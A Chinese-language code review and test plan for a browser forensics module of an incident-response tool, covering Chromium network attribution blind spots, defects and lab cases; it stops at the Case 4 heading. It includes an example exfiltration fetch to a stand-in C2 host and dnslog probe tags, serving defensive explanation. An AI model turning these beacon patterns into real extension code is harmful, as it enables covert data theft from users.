# 浏览器取证模块（Browser Forensics）技术原理深度 Review 与验证方案

> **适用范围**：IRtool v2.x 浏览器取证模块（`irtool-browser-forensics` / `irtool-cdp` / `irtool-native-messaging` / `helper-extension` / `irtool-service` / `irtool-egui`）  
> **定位**：Release 前客观代码审查报告 + Chromium 网络归因技术原理沉淀 + 可复用端到端验证测试方案

---

## 1. 核心问题与第一性原理：为什么定位“Edge 访问恶意域名”这么难？

在真实应急响应场景中，告警通常表现为一个起点：

> 终端/网络设备报出恶意域名（或恶意 IP）访问告警，进程归属为 `msedge.exe` / `chrome.exe`，但无法判断真实触发源——是某个已打开网页的内嵌 302 重定向、评论区漏洞/XSS 触发的 DNSLog 探针、跨站广告 `<iframe>`，还是偷偷在后台发信标的 PUA/恶意扩展？

要设计出真正有效的取证工具，必须先从 **Chromium 内核架构与 Windows 网络观测边界** 的第一性原理出发，而不是凭直觉堆功能。

### 1.1 Chromium 现代网络请求全路径与系统层盲区

```mermaid
flowchart TD
    subgraph Sources["请求触发源（不同安全上下文）"]
        S1["网页主文档 / 内嵌资源\n(img / script / fetch / 302)"]
        S2["跨站 iframe (OOPIF)\n独立 Renderer 进程"]
        S3["页面投机解析\n(link rel=dns-prefetch / preconnect)"]
        S4["扩展 Content Script\n注入宿主页上下文"]
        S5["扩展后台 Service Worker /\nBackground Page / Offscreen"]
    end

    subgraph BrowserCore["Chromium 浏览器进程 / Network Service 进程"]
        WR["chrome.webRequest API\n(受 HideRequest 安全边界隔离)"]
        CDP["DevTools Protocol (CDP)\n需按 Target 逐个 Attach"]
        NET["Network Service 单进程\n(URLRequest + HostResolverImpl + NetLog)"]
        DOH["内置异步 DNS / DoH 栈\n(直连 443，绕过 dnsapi.dll)"]
        OSDNS["Windows DNS Client\n(dnsapi.dll → UDP 53)"]
    end

    subgraph OS["Windows 系统与网络层"]
        SYS22["Sysmon Event 22 / ETW DNS"]
        PCAP["Raw Socket Pcap\n(UDP 53 + TLS SNI)"]
        NETCONN["TCP/UDP 连接表 / Sysmon 3\n(仅见单个 NetworkService PID)"]
    end

    S1 --> WR
    S2 --> WR
    S4 --> WR
    S1 -.-> CDP
    S2 -.-> CDP
    S4 -.-> CDP
    S5 -.-> CDP

    WR --> NET
    S3 --> NET
    S5 --> NET

    NET --> DOH
    NET --> OSDNS

    OSDNS --> SYS22
    OSDNS --> PCAP
    DOH -->|"HTTPS 443 加密\nSysmon 22 完全致盲"| PCAP
    NET -->|"TLS SNI (非 ECH 可见)\nQUIC/HTTP3 与纯 DNSLog 不可见"| PCAP
    NET --> NETCONN
```

从技术原理看，存在 **5 个决定性事实**：

1. **DoH（DNS-over-HTTPS）直接绕过 Windows DNS 栈**：Chrome/Edge 默认开启安全 DNS（`Automatic` 模式会探测当前 DNS 是否支持 DoH 并自动升级，或由用户手动指定 DoH）。请求由 Chromium 内置的 `HostResolverImpl` 直接封装为 HTTPS 发往 443 端口，**根本不调用 `dnsapi.dll`**，导致 Sysmon Event 22 和 Windows DNS-Client ETW 日志完全致盲。
2. **系统层抓包（Pcap SNI）存在三类硬盲区**：
   - **纯 DNSLog 探针**（如 `<link rel="dns-prefetch" href="//xxx.dnslog.cn">` 或解析返回 NXDOMAIN / 无 TCP 建连的 `<img src="http://xxx.dnslog.cn">`）：不产生 TLS ClientHello，无 SNI 可抓；
   - **HTTP/3 (QUIC, UDP 443)** 与 **TLS ECH (Encrypted Client Hello)**：传统 TCP 443 ClientHello SNI 解析抓不到；
   - **无 PID 映射**：网卡包本身不带 PID，靠连接表反查极易漏掉毫秒级短连接。
3. **Chromium 多进程模型下，系统层 PID 无法区分标签页、扩展甚至 Profile**：现代 Chrome/Edge 将所有网络 I/O 汇聚到单个 `--utility-sub-type=network.mojom.NetworkService` 子进程。所有 Tab、所有 iframe、所有扩展发出的连接在 `GetExtendedTcpTable` / Sysmon 3 中看到的都是**同一个 `msedge.exe` PID**，且该子进程命令行通常不含 `--profile-directory`。
4. **“看扩展 `host_permissions` 能否匹配恶意域名”存在严重原理误区**：
   - `host_permissions` 仅决定扩展能否**读取跨域响应体、注入脚本、读写 Cookie 或拦截该站点请求**；
   - 扩展在 Service Worker 或 Content Script 中通过 `fetch("https://c2.evil.com/ping?d=...", { mode: "no-cors" })`、`<img src="http://xxx.dnslog.cn">`、`navigator.sendBeacon()` 偷偷外带数据或触发 DNSLog，**完全不需要在 `manifest.json` 中声明 `evil.com` 的 `host_permissions`**！
   - 因此，`permission_matcher` 匹配不到 ≠ 该扩展无嫌疑。
5. **Chrome 136+ 安全变更对 CDP 的致命影响**：自 Chrome 136（2025 年 4 月）起，为防范窃密木马滥用调试端口绕过 App-Bound Encryption，Chromium 强制要求 `--remote-debugging-port` 必须配合**非默认 `--user-data-dir`** 使用，否则静默忽略。这意味着**无法通过 CDP 接管用户默认日常 Profile**，启动独立临时 Profile 的调试浏览器既没有用户的登录态和已开标签页，也没有用户已安装的 PUA 扩展。

### 1.2 六大取证/观测层能力边界矩阵

| 观测手段 | 是否需提前部署 | 抗 DoH / QUIC / ECH | 网页内嵌资源 / 302 重定向 | 跨站 iframe (OOPIF) | 评论区 `dns-prefetch` | 扩展 Content Script | 扩展后台 SW / BG Page | 可定位到具体 Tab / 扩展 |
|---|---|---|---|---|---|---|---|---|
| **Sysmon 22 / ETW DNS** | 是 | ❌ DoH 致盲 | 仅 Do53 域名 | 仅 Do53 域名 | 仅 Do53 域名 | 仅 Do53 域名 | 仅 Do53 域名 | ❌ 仅到进程名 |
| **Pcap (DNS53 + SNI)** | 是 | ⚠️ 仅非 ECH TCP SNI | ⚠️ 无明文 DNSLog | ⚠️ 同左 | ❌ DoH 下致盲 | ⚠️ 同左 | ⚠️ 同左 | ❌ 无 Tab/扩展 |
| **离线磁盘取证 (History/Sessions/Extensions)** | **否（事后可用）** | ✅ 不受影响 | ⚠️ 仅 main_frame 进 History，子资源不进 | ❌ 不进 History | ❌ 不进 History | ❌ | ❌（但可查扩展清单与源码） | ⚠️ 仅时间窗概率推断 + 静态源码检索 |
| **Helper Extension (`chrome.webRequest`)** | 需加载到当前运行中的 Profile（**无需重启浏览器**） | ✅ 协议栈最上层 | ✅（需补 `onBeforeRedirect`） | ✅（通过 `tabId` + `frameId`） | ❌ 非 HTTP 请求 | ✅（可拿到 `tabId` + `initiator`） | ❌ 受 `HideRequest` 安全隔离 | ✅ **可精确到 Tab URL/Title 与部分扩展** |
| **CDP 远程调试** | 需重启且 Chrome 136+ 只能开隔离 Profile | ✅ 协议栈最上层 | ✅（含 `redirectResponse`） | ⚠️ 需 Attach `iframe` target | ❌ 通常不发 `requestWillBeSent` | ✅（含**完整 JS 调用栈**） | ✅（Attach `service_worker`/`background_page`） | ✅ **沙箱复现铁证（含 JS CallStack）** |
| **Chromium 原生 NetLog (`edge://net-export`)** | **否（直接在运行中的 Edge 随时录制，无需重启/无需装扩展）** | ✅ **全可见（含 DoH 内部查询）** | ✅ `URL_REQUEST` 全记录 | ✅ | ✅ **`HOST_RESOLVER_IMPL_JOB` 全记录** | ✅ | ✅ **可记录所有扩展 SW 流量与扩展 ID** | ⚠️ 需解析 NetLog JSON（结合 `NetworkIsolationKey`/Referer 还原来源） |

---

## 2. 当前 IRtool 浏览器取证模块代码 Review 发现汇总

以下结论均基于源码逐行审计，不含猜测。按严重度分为 **P0（功能完全不可用/必败）**、**P1（无法满足核心定位目标）**、**P2（逻辑缺陷与严谨性问题）**。

### 2.1 P0 阻断级缺陷（Release 前必须处理）

| 编号 | 问题摘要 | 精确代码位置 | 根因分析与实际后果 | 修复方向 |
|---|---|---|---|---|
| **P0-1** | **`irtool-egui` 从未启动 Native Messaging 队列轮询器** | 定义：[browser_forensics.rs:523](file:///d:/code/project/IRtool-next/crates/irtool-service/src/services/browser_forensics.rs#L523)<br>缺失调用：[lib.rs:235-248](file:///d:/code/project/IRtool-next/crates/irtool-egui/src/lib.rs#L235-L248)、[app.rs](file:///d:/code/project/IRtool-next/crates/irtool-egui/src/app.rs) | 旧 Tauri 迁移到纯 egui 时漏掉了后台轮询任务。全仓库无任何地方调用 `publish_native_events`。即使 Helper Extension 正常连接 NMH 并写入 `%TEMP%\irtool\attr-queue\attr-queue.jsonl`，`irtool-egui` 永远不消费，底栏永远显示「扩展未连接」，主表永远「等待 Helper Extension 上报事件」。 | 在 `irtool-egui` 启动时（或封装进 `BrowserForensicsService::start_native_queue_polling`）启动 500ms 后台任务调用 `publish_native_events(&ctx.event_bus, &ctx.extension_connection)`。 |
| **P0-2** | **便携版 Release 打包遗漏 NMH 二进制与 `helper-extension/`** | [build-portable.ps1:18-39](file:///d:/code/project/IRtool-next/scripts/build-portable.ps1#L18-L39)<br>依赖方：[install_helper.rs:66-75,127-137](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/install_helper.rs#L66-L75)<br>另见：[native-messaging-install.ps1:94](file:///d:/code/project/IRtool-next/scripts/native-messaging-install.ps1#L94) | `build-portable.ps1` 只构建 `-p irtool-egui`，未构建 `-p irtool-native-messaging`，也未复制 `irtool-native-messaging-host.exe` 和 `helper-extension/` 到发布包。Release 包中点击「安装 NMH」必报 `not found`，且无法加载扩展。另外独立脚本 `native-messaging-install.ps1` 将注册表 `(Default)` 直接指向 `.exe` 而非清单 `.json`，不符合 Chrome/Edge 规范。 | `build-portable.ps1` 增加构建 `irtool-native-messaging` 并拷贝 `irtool-native-messaging-host.exe` 与 `helper-extension/` 到发布根目录；修正或下线 `native-messaging-install.ps1`。 |
| **P0-3** | **`session_recovery.rs` SNSS 二进制格式解析完全错误** | [session_recovery.rs:95-325](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/session_recovery.rs#L95-L325) | 存在三层根本错误：① 优先读 `Tabs_<id>`（这是 `TabRestoreService` **最近关闭标签页**，**当前打开标签页在 `Session_<id>`**）；② 记录头按 `[u8 type][u32 len]`（5 字节）解析，实际 Chromium `CommandStorageBackend` 是 `[u16 size][u8 command_id]`（2 字节 LE 长度包含 1 字节 ID）；③ 载荷按 Protobuf 解析，实际是 Chromium **`base::Pickle`**（4 字节对齐二进制流，Title 为 UTF-16LE）。真实浏览器扫描必返回空列表或全是解析错误（单测是用手造假 protobuf 通过的）。 | 按 Chromium `components/sessions/core/` 规范重写 SNSS + `base::Pickle` 解析器，读取 `Sessions/Session_<max_id>` 并重放 `kCommandUpdateTabNavigation(6)` / `kCommandSetSelectedNavigationIndex(7)` / `kCommandTabClosed(16)` / `kCommandWindowClosed(17)` / `kCommandSetActiveWindow(20)` 等状态机。 |
| **P0-4** | **`history.rs` 导航链 SQL 查询不存在的列 `v.referrer`** | [history.rs:170-181](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/history.rs#L170-L181)<br>附带：[history.rs:71-83](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/history.rs#L71-L83) | 真实 Chrome/Edge 的 `History` 库 `visits` 表**不存在 `referrer` 列**（Chrome 117+ 为 `external_referrer_url TEXT`，老版本无此列）。`conn.prepare` 直接报错 `no such column: v.referrer`，`build_navigation_chain` 永远返回空。另 `transition_to_string` 的低位枚举错位（把 `3=AUTO_SUBFRAME` 误标 `FORM_SUBMIT`，`4=MANUAL_SUBFRAME` 误标 `REDIRECT`，`5=GENERATED` 误标 `RELOAD`），而下方 `parse_transition_full` 是正确的却未被采用。 | 通过 `PRAGMA table_info(visits)` 动态检测 `external_referrer_url` / `opener_visit` 列；统一改用 `parse_transition_full` 映射 `TransitionCore`。 |
| **P0-5** | **`sqlite.rs` 锁回退失效 + WAL 后置复制 + 临时文件泄露与并发冲突** | [sqlite.rs:44-56,76-147](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/sqlite.rs#L44-L56) | ① 策略 1 直接 `SQLITE_OPEN_READ_ONLY` 打开被锁库时不报错（SQLite 延迟到首次 SQL 才加锁），导致永远不进策略 2 复制回退，随后调用方查询遇到 `SQLITE_BUSY` 静默返回空；② 策略 2 先 `Connection::open` 再复制 `-wal`/`-shm`，打开瞬间看不到未 checkpoint 的最新历史/下载记录；③ `Drop::drop` 执行时 `self.conn` 句柄尚未释放，Windows 下 `remove_file` 必失败泄露临时文件；④ 临时文件名 `History-{pid}-` 固定，`tokio::join!` 并发读 History 与 Downloads 会互相覆盖冲突。 | 浏览器取证始终走“**唯一临时文件名（原子计数/UUID）→ 先拷主库 + `-wal` + `-shm` → 再打开**”的快照策略；`TempDbConnection` 用 `Option<Connection>` 在 `Drop` 中先 `self.conn.take()` 释放句柄再删文件。 |
| **P0-6** | **自动归因链路断链：`browser_ip_index` 对域名规则恒空，IP 规则空域名又被 UI 丢弃** | [network.rs:313-345](file:///d:/code/project/IRtool-next/crates/irtool-service/src/services/network.rs#L313-L345)<br>[pcap.rs:36-49](file:///d:/code/project/IRtool-next/crates/irtool-service/src/services/pcap.rs#L36-L49)<br>[browser_forensics.rs(egui):392-416,536-538](file:///d:/code/project/IRtool-next/crates/irtool-egui/src/pages/browser_forensics.rs#L392-L416) | `network.rs` 仅在 IP 命中 `MonitorAlert` 后才把 `(remote_ip, pid, proc_name)` 写入 `browser_ip_index`。当告警来自**域名规则**（pcap SNI/DNS 触发）时，net-monitor 无告警 → 索引为空 → `pcap.rs` 反查永远 `None`。而当告警来自 **IP 规则**时，`network.rs` 发出的 payload 里 `domain` 为空字符串，前端 `trigger_context_attribution` 第 536 行 `if domain.trim().is_empty() { return; }` 直接丢弃。 | `network.rs` 应对**所有观测到的浏览器外连**（而不仅是已告警连接）无条件刷新 `browser_ip_index`；前端在 `domain` 为空但 `ip` 非空时应以 `ip` 作为目标执行归因（或允许仅按时间窗 + IP 归因）。 |
| **P0-7** | **`irtool-cdp` 用 `MonotonicTime` 当 Unix Epoch 做时间窗比对** | [events.rs:101](file:///d:/code/project/IRtool-next/crates/irtool-cdp/src/events.rs#L101)<br>[attribution.rs:83](file:///d:/code/project/IRtool-next/crates/irtool-cdp/src/attribution.rs#L83) | CDP `Network.requestWillBeSent` 中 `timestamp` 是单调相对时钟（秒），真正的 Unix 时间戳是 **`wallTime`**。与 Unix epoch 做 `±5s` 差值比较在真实浏览器中差值约 17 亿秒，恒为 `false`。 | 解析并优先使用 `params.wallTime`（缺失时用本地接收时刻回退）。 |

---

### 2.2 P1 核心能力与原理缺口（决定模块是否“真能定位到标签页或扩展”）

| 编号 | 问题摘要 | 精确代码位置 | 技术原理与实战影响 | 改进建议 |
|---|---|---|---|---|
| **P1-1** | **Helper Extension 未采集 `tabId` / 标签页 URL 与标题 / `frameId` / 重定向链 / 服务端 `ip`，且丢弃 `ws://`/`wss://`** | [manifest.json:13](file:///d:/code/project/IRtool-next/helper-extension/manifest.json#L13)<br>[service_worker.js:565-638](file:///d:/code/project/IRtool-next/helper-extension/service_worker.js#L565-L638) | 目标是定位到**具体标签页或扩展**，但当前只上报了 `initiator`（仅 Origin，不含具体页面路径和标题）。面对“A 页面嵌 B 广告 iframe 再请求 C 恶意域名”或“302 跳转”，完全丢失了源标签页身份。同时丢弃 WebSocket（`!url.startsWith("http")`），且未监听 `onResponseStarted` 拿 `details.ip`（DoH 下将域名与系统层 IP 告警桥接的关键纽带）。 | ① `manifest.json` 增加 `"tabs"` 权限；② 维护轻量 `tabCache`（监听 `tabs.onUpdated`/`onRemoved` + `tabs.get` 回退）同步解析 `tabUrl`/`tabTitle`；③ 记录 `tabId`/`frameId`/`parentFrameId`/`documentUrl`；④ 监听 `onBeforeRedirect` 记录跳转链，监听 `onResponseStarted` 回填 `serverIp`；⑤ 放行 `ws://`/`wss://`；⑥ UI 事件表增加「来源标签页/扩展」和「Initiator/跳转链」展示。 |
| **P1-2** | **CDP 模式与用户现场脱节 + 遗漏 OOPIF/Worker/Offscreen + 丢失 `documentURL` 与 JS 调用栈 + 无域名过滤** | [browser_forensics.rs:261-317](file:///d:/code/project/IRtool-next/crates/irtool-service/src/services/browser_forensics.rs#L261-L317)<br>[cdp_capture.rs:46-113](file:///d:/code/project/IRtool-next/crates/irtool-service/src/services/cdp_capture.rs#L46-L113) | ① Chrome 136+ 迫使调试浏览器开在空白临时目录，无法接管用户当前已告警的 Edge（应明确其定位为“隔离复现/沙箱分析模式”而非实时接管原浏览器）；② `should_attach_target` 排除了 `iframe`（Site Isolation 下的跨站 OOPIF）、`worker`、`shared_worker`、`other`（MV3 Offscreen Document）；③ `build_payload` 丢弃了 `cdp_req.document_url` 和最有价值的 `cdp_req.initiator.stack`（JS 调用栈）；④ 未应用 `watch_targets` 过滤，正常页面百余条静态资源瞬间冲爆 `MAX_EXT_EVENTS = 500`。 | ① 在 UI 文案明确 CDP 适用场景（隔离复现/扩展 SW 深度抓包），避免误导用户以为点一下就能抓原 Edge；② 使用 `Target.setAutoAttach` 覆盖 `page`/`iframe`/`service_worker`/`background_page`/`worker`/`other`；③ 保留 `documentURL`、JS `stack` 顶层帧、`redirectResponse`；④ 将 `watch_targets` 过滤同样应用于 CDP 事件流（或提供开关）。 |
| **P1-3** | **扩展清单漏扫侧载/未打包扩展 + `install_source` 失真 + 依赖 `host_permissions` 的认知盲区** | [extension_inventory.rs:104-195,332-407](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/extension_inventory.rs#L104-L195)<br>[permission_matcher.rs:50-77](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/permission_matcher.rs#L50-L77)<br>[core.rs:41-46](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/core.rs#L41-L46) | ① 仅扫 `<Profile>/Extensions/`，完全漏掉开发者模式未打包扩展（PUA 常见持久化方式）与命令行加载扩展（它们路径记录在 `Preferences`/`Secure Preferences` 的 `extensions.settings.<id>.path`）；② 真实 Chromium 用整数 `location` 字段标识来源（4=UNPACKED, 3=EXTERNAL_REGISTRY, 9=EXTERNAL_POLICY），不存在 `"install_source": "side_loaded"`，`side_loaded` 标记永远不亮；③ `core.rs` 定义了 `ExtensionInstallForcelist` 注册表路径但从未扫描；④ MV2 `permissions` 中的非 `<all_urls>` host pattern 未参与匹配；⑤ **最关键**：扩展发 `no-cors` / `<img>` / `sendBeacon` 不需要目标域名 `host_permissions`，单靠权限匹配会漏判 PUA 扩展。 | ① 以 `Preferences` + `Secure Preferences` 的 `extensions.settings` 为主索引（合并磁盘 `Extensions/` + 任意外部 `path` + 策略注册表 `ExtensionInstallForcelist`）；② 正确映射 `location` 枚举识别侧载/未打包/组策略强制安装；③ 补齐 MV2 host pattern 和 `*://*/*` 判定；④ **新增扩展目录源码静态检索**（在扩展 `.js`/`.json` 文件中搜索目标域名/IP/硬编码外连 URL，作为事后定位 PUA 扩展的强证据！）。 |
| **P1-4** | **自我清理（Self-Cleanup）判定逻辑反转 + 文件队列竞态 + UAC 跨账号路径错位** | [service_worker.js:261-307](file:///d:/code/project/IRtool-next/helper-extension/service_worker.js#L261-L307)<br>[browser_forensics.rs:444-467](file:///d:/code/project/IRtool-next/crates/irtool-service/src/services/browser_forensics.rs#L444-L467)<br>[install_helper.rs:32-55](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/install_helper.rs#L32-L55) | ① 扩展卸载检查通过 `connectNative` 试连，但 NMH 由浏览器独立拉起，即使 `IRtool.exe` 早已退出，NMH 仍会保持管道打开 >1s 导致 `timedOut=true` 误判在线，永远不会自动卸载；② `attr-queue.jsonl` 读后 `truncate` 存在与 NMH `append` 的竞态丢事件窗口；③ 若普通用户通过另一管理员账号 UAC 提权运行 `IRtool.exe`，`%LOCALAPPDATA%`/`%TEMP%`/`HKCU` 全指向管理员账号，导致扫错 Profile、NMH 注册到错用户、队列文件两头不可见。 | ① IRtool 在线状态应由主进程在 `config.json`/心跳文件或 Named Pipe 服务端体现（NMH 若连不上主进程 Named Pipe 则立即退出，一并解决队列竞态与离线感知！）；② 若维持文件队列，改为独立分片文件或 offset 游标；③ 跨用户 UAC 场景至少检测并提示当前 `USERNAME` 与目标浏览器进程所属用户不一致，必要时支持枚举 `C:\Users\*`。 |

---

### 2.3 P2 逻辑与体验细节问题

1. **History 分层时间窗重复计分与重复条目**（[history.rs:411-482](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/history.rs#L411-L482)、[context_attribution.rs:115-119](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/context_attribution.rs#L115-L119)）：`±5s` 命中条目在 `±15s` 和 `±30s` 会被重复查出 3 次；且 `best_total_score` 将所有活动的 `score.total` 直接 `.sum()` 求和，2 条无关记录叠加即可虚高突破 70 分误判 `Probable`（应按 `visit_id` 去重，且 `overall_score` 应取 `aggregate_activity_score().total` 而非累加和）。
2. **`is_official_store_url` 子串绕过**（[extension_risk.rs:237-239](file:///d:/code/project/IRtool-next/crates/irtool-browser-forensics/src/extension_risk.rs#L237-L239)）：`url.contains("google.com")` 可被 `https://evil.com/?x=google.com` 绕过，应解析 URL `host_str()` 后做域名后缀校验。
3. **`send_config` 覆盖丢失 `selfCleanupTimeoutMin`**（[browser_forensics.rs:642-648](file:///d:/code/project/IRtool-next/crates/irtool-service/src/services/browser_forensics.rs#L642-L648)）：下发关注目标时重建 JSON 覆盖 `config.json`，抹掉了用户设置的清理超时时间。
4. **`extension_list` 上报数据被丢弃**（[browser_forensics.rs:571-597](file:///d:/code/project/IRtool-next/crates/irtool-service/src/services/browser_forensics.rs#L571-L597)）：Helper Extension 通过 `chrome.management.getAll()` 上报了完整的实时扩展清单（包含侧载/未打包扩展），后端解析完仅打了 `debug!` 日志就丢弃了，未与扩展清单视图融合。
5. **UI 浏览器切换未联动上下文查询进程名**（[browser_forensics.rs(egui):1181-1199](file:///d:/code/project/IRtool-next/crates/irtool-egui/src/pages/browser_forensics.rs#L1181-L1199)）：切换顶栏到 `Edge` 时，下方输入框仍默认 `chrome.exe`。
6. **`service_worker.js` 域名过滤大小写敏感**（[service_worker.js:114-132](file:///d:/code/project/IRtool-next/helper-extension/service_worker.js#L114-L132)）：`filterDomains` 未统一 `.toLowerCase()`；且 `sysmon.rs:154` 将 `process_path` 误当作 `cmdline` 传入 `BrowserMaliciousConnectionPayload`。

---

## 3. 补齐盲区的架构级思考：如何构建“零盲区”应急归因工作流？

回顾你的核心目标——**“用户已触发 Edge 恶意域名告警，存在 DoH，需定位具体标签页或扩展”**——单一手段在现代 Chromium 上存在客观物理边界，建议将 IRtool 浏览器取证收束为**四层互补流水线**：

```mermaid
flowchart LR
    A["告警起点\nEdge 访问 evil.com"] --> B["第 1 层：零侵入离线快筛\n(立即执行，无需重启 Edge)"]
    B --> B1["修复后的 History/Downloads/Session_* 扫描\n+ 扩展全量清单(含未打包/策略)\n+ 扩展目录 JS/JSON 关键词静态检索"]
    B1 -->|"未命中静态特征\n且告警仍在持续/可复现"| C["第 2 层：无重启实时捕获\n(在原 Edge 直接抓真实环境)"]
    C --> C1["方案 2A: Helper Extension\n(补齐 tabId/TabURL/Title/重定向链/ServerIP)\n→ 精准定位网页/iframe/重定向/ContentScript"]
    C --> C2["方案 2B: edge://net-export 日志导入\n(0 安装、0 重启，直接解析 NetLog JSON)\n→ 补齐 DoH + dns-prefetch + 扩展 SW 盲区"]
    C -->|"需要 JS 调用栈级铁证\n或深度调试可疑扩展/URL"| D["第 3 层：CDP 隔离复现模式\n(独立调试 Profile)"]
    D --> D1["全 Target AutoAttach\n(含 OOPIF iframe + SW + Worker)\n→ 捕获完整 JS CallStack"]
```

**特别推荐新增高性价比能力（投入小、实战收益极高）**：
1. **扩展目录静态源码 IOC/域名检索**：在「上下文归因 / 域名查询」时，除匹配 `host_permissions` 外，直接对当前 Profile 所有已安装扩展（含未打包扩展外部路径）的 `.js`/`.json`/`.html` 文件做快速字符串匹配（目标域名、去掉子域的主域名、常见混淆特征如 `atob`/`eval`/`dnslog`）。很多 PUA/恶意扩展的 C2 域名直接写在脚本里，**事后 1 秒即可铁证锁定**！
2. **`chrome://net-export` / `edge://net-export` 日志导入解析器**：
   - **实战优势**：应急时无需关用户 Edge、无需装扩展、无需开开发者模式，直接在用户告警的 Edge 里新开标签页访问 `edge://net-export` 点开始录制 → 等告警复现或停留 30 秒 → 停止并保存 JSON → 拖进 IRtool 解析。
   - **解析内容**：过滤目标域名关联的 `HOST_RESOLVER_IMPL_JOB`（涵盖 DoH 与 `dns-prefetch`）和 `URL_REQUEST`（提取 `url`、`referer`、`network_isolation_key`、`chrome-extension://<id>` 来源、`redirect` 链、解析 IP），彻底消灭 **DoH + `dns-prefetch` + 其他扩展 SW** 三大盲区！

---

## 4. 完整端到端测试与排查验证方案（可复用靶场手册）

不要靠肉眼猜代码对不对，建议按以下 **5 组对照实验**，在本地搭建**全可控微型靶场**逐项验证每一层能力的真实表现。

### 4.1 本地良性测试靶场搭建（安全可控、零恶意/零 dnslog 风险）

> **测试安全规范**：严禁在个人/测试机上访问真实恶意域名或公开 dnslog 平台。统一使用一组**正常无害但日常极少访问的公开站点**作为对照探针（便于与日常浏览流量清晰区分，可按需通过 `--probe-domains` 替换）：
> - `ip138.com`（评论区隐蔽 `<img>` 与 `<link rel="dns-prefetch">` 探针）
> - `neverssl.com`（模拟 PUA 扩展后台 Service Worker 静默外连）
> - `httpbin.org`（多跳 302 落地页与 Content Script 注入请求）
> - `example.org`（跨站 OOPIF `<iframe>` 发起的第三方 `no-cors fetch`）
> - `icanhazip.com`（额外 DoH / `dns-prefetch` 对照探针）

直接运行 [scripts/test-browser-forensics-lab.py](../../scripts/test-browser-forensics-lab.py) 即可一键拉起双端口本地靶场（`:18080` 主站 + `:18081` 跨站 OOPIF）并在 `%TEMP%\irtool-forensics-lab\test-pua-ext` 自动生成零 `host_permissions` 的模拟 PUA MV3 扩展：

```powershell
# 默认模式（使用上述 5 个良性不常用测试站点）
python scripts/test-browser-forensics-lab.py

# 如需完全离线测试（全部回环到 127.0.0.1，零外网流量）
python scripts/test-browser-forensics-lab.py --offline-only
```

---

### 4.2 五组核心验证用例矩阵

#### Case 1：离线取证准确性验证（修复 P0-3 / P0-4 / P0-5 / P1-3 后必过）

| 步骤 | 操作 | 预期结果（验收标准） |
|---|---|---|
| 1.1 锁定库 + WAL 实时读取 | 保持 Edge **打开运行状态**，新访问 `http://benign-forum.test:18080/redir-entry`（不关浏览器，此时记录极可能仍在 `History-wal` 未 checkpoint） | 点击 IRtool「扫描」，**历史记录**立即出现刚刚访问的 URL，不报 `SQLITE_BUSY`，`%TEMP%\irtool-browser-forensics\` 无残留泄露文件 |
| 1.2 导航链回溯 | 在上下文归因输入 `evil-c2.test` + `msedge.exe` 查询 | `navigation_chain` 非空，准确串联 `landing ← hop1 ← redir-entry`，`transition` 显示正确的核心类型与 `ServerRedirect` 限定符 |
| 1.3 当前打开标签页恢复 | Edge 保持打开 3 个标签页（含 `benign-forum.test/post`）后点扫描 | 「当前标签页」正确列出这 3 个正在打开的标签页 URL 与中文/英文标题，`parse_errors` 为空（而非读取已关闭的 `Tabs_*`） |
| 1.4 扩展清单全量识别 | Edge 已通过开发者模式加载桌面目录的 `test-pua-ext` | 「扩展清单」必须能扫出 `test-pua-ext`，标记为 `unpacked` / `side_loaded`；静态源码搜索命中 `evil-c2.test` |

#### Case 2：Helper Extension 实时链路与标签页归因验证（修复 P0-1 / P0-2 / P1-1 / P1-4 后必过）

| 步骤 | 操作 | 预期结果（验收标准） |
|---|---|---|
| 2.1 便携包零依赖部署 | 使用 `scripts/build-portable.ps1` 构建 Release ZIP，解压到全新目录运行 `IRtool.exe` | 目录包含 `IRtool.exe`、`irtool-native-messaging-host.exe`、`helper-extension\`；向导安装 NMH 成功；加载扩展后 5 秒内底栏变为**「扩展已连接」** |
| 2.2 评论区 `<img>` 归因 | 在 Edge 访问 `benign-forum.test:18080/post`，在 IRtool 下发关注目标 `evil-c2.test` | 事件流捕获 `pixel.gif`，**明确展示源标签页 `benign-forum.test/post`（含标题）、`tabId`、`resourceType=image`、服务端 `ip=127.0.0.1`** |
| 2.3 跨站 OOPIF iframe 归因 | 观察同一页面的 `from-iframe` 请求 | 事件流捕获 `from-iframe`，`initiator` 为 `ad-iframe.test`，**同时能通过 `tabId` 关联到顶层宿主页 `benign-forum.test/post`** |
| 2.4 302 重定向链归因 | 访问 `benign-forum.test:18080/redir-entry` | 捕获完整跳转链 `redir-entry → evil-redirect.test/hop1 → evil-c2.test/landing` |
| 2.5 PUA 扩展边界实测 | 观察 `from-content-script`、`from-cs-fetch` 与 `from-ext-sw` | 记录实测边界：① Content Script 发起请求在 Edge/Chrome 当前版本下的 `initiator` 与 `tabId` 实际表现；② 确认 `from-ext-sw` 是否因 `HideRequest` 不可见（写入已知边界文档） |
| 2.6 断开与自清理验证 | 退出 `IRtool.exe`，观察自清理超时（设为 1 分钟测试） | 扩展能准确感知 `IRtool.exe` 已退出（不被独立运行的 NMH 误导），超时后自动卸载 |

#### Case 3：DoH 对照与纯 DNSLog 盲区验证

| 步骤 | 操作 | 预期结果（验收标准） |
|---|---|---|
| 3.1 关闭 Edge 安全 DNS | 访问含 `<link rel="dns-prefetch" href="//prefetch-probe.<dnslog>">` 与 `<img src="https://img-probe.<dnslog>/a.gif">` 的页面 | Sysmon 22 可见两条 DNS 查询；Pcap 可见 UDP 53 查询；Helper Extension 可见 `img-probe` 不可见 `prefetch-probe` |
| 3.2 开启 Edge 安全 DNS（DoH，如 AliDNS/Cloudflare） | 清除 DNS 缓存后访问同一页面（换新随机子域名防缓存） | **验证假设**：Sysmon 22 与 Pcap UDP 53 **均不可见**；Pcap SNI 仅可见 `img-probe`（若有 TCP/TLS 建连）而**不见 `prefetch-probe`**；Helper Extension **仍可见 `img-probe`**；`edge://net-export` 录制日志中 **`prefetch-probe` 与 `img-probe` 全部可见** |

#### Case 4：CDP 隔离复现模式验证（修复 P0-7 / P1-2 后必过）

